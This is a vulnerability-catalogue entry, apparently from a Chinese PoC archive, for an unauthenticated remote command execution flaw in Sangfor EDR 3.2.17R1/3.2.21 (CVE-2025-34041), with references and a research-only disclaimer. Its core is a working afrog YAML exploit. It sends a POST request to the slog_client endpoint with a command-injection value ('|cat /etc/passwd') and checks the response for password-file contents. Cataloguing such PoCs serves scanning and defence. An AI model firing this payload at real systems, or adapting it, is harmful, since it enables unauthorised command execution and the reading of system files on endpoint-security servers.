---
title: 'sangfor-edr-cssp-rce: Sangfor EDR 3.2.17R1/3.2.21 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: 深信服
product: Sangfor EDR
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sangfor-edr-cssp-rce.yaml
biupoc_url: https://poc.biu.life/ti/ZCRwS5YxbLfL2hYIhiIECN2Kvhmk7746x9TZr2t17CU-r8A7OtHizxixwZ6Y8mCCmpmC4Rb8wwBul8gQkRHB7F62B9mgHD6UogOl18JKj5YK4nJU9jWd4MKx
references:
- https://beaglesecurity.com/blog/vulnerability/sangfor-edr-3-2-17R1-3-2-21-rce.html
- https://github.com/emadshanab/goby-poc/blob/main/Sangfor-EDR-3.2.21-Arbitrary-code-execution-vulnerability.json
- https://www.sangfor.com/blog/cybersecurity/sangfor-endpoint-secure-remote-command-execution-vulnerability
- https://www.sentinelone.com/vulnerability-database/cve-2025-34041/
- https://vulncheck.com/advisories/sangfor-edr-command-injection
- https://s4e.io/tools/sangfor-edr-remote-code-execution
- https://nsfocusglobal.com/sangfor-edr-remote-command-execution-vulnerability-handling-guide/
- https://nvd.nist.gov/vuln/detail/CVE-2025-34041
---

# sangfor-edr-cssp-rce: Sangfor EDR 3.2.17R1/3.2.21 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZCRwS5YxbLfL2hYIhiIECN2Kvhmk7746x9TZr2t17CU-r8A7OtHizxixwZ6Y8mCCmpmC4Rb8wwBul8gQkRHB7F62B9mgHD6UogOl18JKj5YK4nJU9jWd4MKx) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Sangfor EDR
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sangfor EDR 3.2.17R1/3.2.21 allows remote unauthenticated users to to execute arbitrary commands.app="sangfor"

## PoC

```yaml
id: sangfor-edr-cssp-rce

info:
    name: Sangfor EDR 3.2.17R1/3.2.21 - Remote Code Execution
    author: pikpikcu
    severity: critical
    verified: false
    description: |
        Sangfor EDR 3.2.17R1/3.2.21 allows remote unauthenticated users to to execute arbitrary commands.
        app="sangfor"
    reference:
        - https://www.cnblogs.com/0day-li/p/13650452.html

rules:
    r0:
        request:
            method: POST
            path: /api/edr/sangforinter/v2/cssp/slog_client?token=eyJtZDUiOnRydWV9
            body: |
                {"params":"w=123\"'1234123'\"|cat /etc/passwd"}
        expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_sangfor-edr-cssp-rce-sangfor-edr-3-2-17r1-3-2-21-remote-code-execution.yaml`](../../pocs/2025/2025_sangfor-edr-cssp-rce-sangfor-edr-3-2-17r1-3-2-21-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sangfor-edr-cssp-rce.yaml
- https://beaglesecurity.com/blog/vulnerability/sangfor-edr-3-2-17R1-3-2-21-rce.html
- https://github.com/emadshanab/goby-poc/blob/main/Sangfor-EDR-3.2.21-Arbitrary-code-execution-vulnerability.json
- https://www.sangfor.com/blog/cybersecurity/sangfor-endpoint-secure-remote-command-execution-vulnerability
- https://www.sentinelone.com/vulnerability-database/cve-2025-34041/
- https://vulncheck.com/advisories/sangfor-edr-command-injection
- https://s4e.io/tools/sangfor-edr-remote-code-execution
- https://nsfocusglobal.com/sangfor-edr-remote-command-execution-vulnerability-handling-guide/
- https://nvd.nist.gov/vuln/detail/CVE-2025-34041
